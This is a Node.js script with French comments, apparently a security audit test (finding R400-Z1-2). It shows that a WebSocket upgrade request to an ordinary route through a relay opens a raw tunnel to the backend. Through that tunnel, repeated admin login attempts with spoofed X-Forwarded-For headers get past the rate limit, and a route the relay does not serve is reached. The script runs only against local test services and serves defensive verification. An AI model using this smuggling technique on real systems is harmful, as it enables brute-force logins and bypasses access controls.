// R400-Z1-2 : par le relais « entree », une demande WebSocket vers une route ordinaire ouvre un tuyau brut vers le
// service ; les requêtes suivantes y passent avec les en-têtes de l'attaquant, sans le relais.
//   node z1-2-relais-tuyau.mjs <dossier des services>
import { connect } from 'node:net';
import * as A from './aide.mjs';

const racine = process.argv[2];
const r = {};
try {
  // Le service des comptes permet trois essais de connexion par adresse.
  const P = await A.lancerServices(racine, ['comptes', 'catalogue', 'commandes'], { comptes: { HUMALIS_LIMITE_CONNEXION: '3', ERREURS_ADRESSE: 'https://127.0.0.1:9/e', ERREURS_CLE: 'c' } });
  const E = P.entree;
  const faux = { email: A.ADMIN, password: 'Faux-Mot-De-Passe-1!' };
  // Le témoin : par le chemin ordinaire, le quatrième essai est refusé, quelle que soit l'adresse d'origine écrite par le client.
  r.ordinaire = [];
  for (let i = 0; i < 6; i++) r.ordinaire.push((await A.requete(E.base, 'POST', '/auth/login', { 'x-forwarded-for': '9.9.9.' + i }, faux)).s);
  // L'attaque : une demande WebSocket vers une route qui n'en est pas un, puis huit essais dans le même tuyau.
  const corps = JSON.stringify(faux);
  /** Une demande WebSocket (ses en-têtes au choix), puis huit essais et une adresse hors table dans la même connexion. */
  const attaquer = (chemin, entetes) =>
    new Promise((fin) => {
      let texte = '';
      let fermee = false;
      const s = connect(E.port, '127.0.0.1', async () => {
        s.write('GET ' + chemin + ' HTTP/1.1\r\nHost: x\r\n' + entetes + '\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n');
        await A.pause(500);
        for (let i = 0; i < 8 && !fermee; i++) {
          s.write('POST /auth/login HTTP/1.1\r\nHost: x\r\nX-Forwarded-For: 7.7.7.' + i + '\r\nContent-Type: application/json\r\nContent-Length: ' + corps.length + '\r\n\r\n' + corps);
          await A.pause(150);
        }
        // Une adresse que le relais ne sert pas (elle n'est pas dans sa table) : atteinte quand même, par le tuyau ?
        if (!fermee) s.write('GET /dashboard/summary HTTP/1.1\r\nHost: x\r\n\r\n');
        await A.pause(400);
        s.destroy();
        const statuts = [...texte.matchAll(/HTTP\/1\.1 (\d+)/g)].map((m) => Number(m[1]));
        fin({ premiereReponse: statuts[0] ?? null, suite: statuts.slice(1), fermeeParLeRelais: fermee });
      });
      s.on('data', (d) => (texte += d));
      s.on('end', () => (fermee = true));
      s.on('close', () => (fermee = true));
      s.on('error', () => (fermee = true));
    });
  const attaque = await attaquer('/api/annonces', 'Upgrade: websocket\r\nConnection: Upgrade');
  r.premiereReponse = attaque.premiereReponse;
  r.tuyau = attaque.suite.slice(0, 8);
  r.adresseHorsTable = attaque.suite[8] ?? null;
  r.fermeeParLeRelais = attaque.fermeeParLeRelais;
  // Les autres écritures de la même demande, vers le service des comptes et vers un autre service.
  r.variantes = {};
  for (const [nom, [chemin, entetes]] of Object.entries({
    connexionDouble: ['/api/annonces', 'Upgrade: websocket\r\nConnection: keep-alive, Upgrade'],
    majuscules: ['/api/annonces', 'Upgrade: WebSocket\r\nConnection: upgrade'],
    avecRequete: ['/api/annonces?x=1', 'Upgrade: websocket\r\nConnection: Upgrade'],
    routeDesComptes: ['/auth/me', 'Upgrade: websocket\r\nConnection: Upgrade'],
    autreService: ['/api/produits', 'Upgrade: websocket\r\nConnection: Upgrade'],
  })) r.variantes[nom] = await attaquer(chemin, entetes);
  r.parLeRelais = (await A.requete(E.base, 'GET', '/dashboard/summary')).s;
  // Le relais sert toujours : une lecture ordinaire, après tout cela.
  r.lectureOrdinaire = (await A.requete(E.base, 'GET', '/api/annonces')).s;
} catch (erreur) {
  r.erreur = String(erreur?.stack ?? erreur);
} finally {
  A.toutArreter();
}
console.log(JSON.stringify(r));
process.exit(r.erreur ? 1 : 0);
